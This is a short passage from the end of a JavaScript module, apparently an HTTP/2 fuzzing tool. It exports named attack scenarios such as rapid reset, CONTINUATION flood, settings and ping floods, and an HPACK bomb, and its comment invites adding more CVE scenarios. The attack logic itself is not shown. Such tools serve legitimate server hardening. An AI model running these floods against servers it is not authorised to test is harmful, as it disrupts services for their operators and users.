        console.error(`[FUZZ] Flow Control Fuzz failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}


module.exports = {
    rapidResetAttack,
    continuationFlood,
    settingsFlood,
    pingFlood,
    emptyFramesFlood,
    ignoreMaxConcurrentStreams,
    erraticWindowUpdate,
    protocolViolation,
    hpackBomb,
    invalidHeader,
    invalidFrameSize,
    paddingFuzz,
    priorityFuzz,
    flowControlFuzz,
    // Add other CVE scenarios here
};
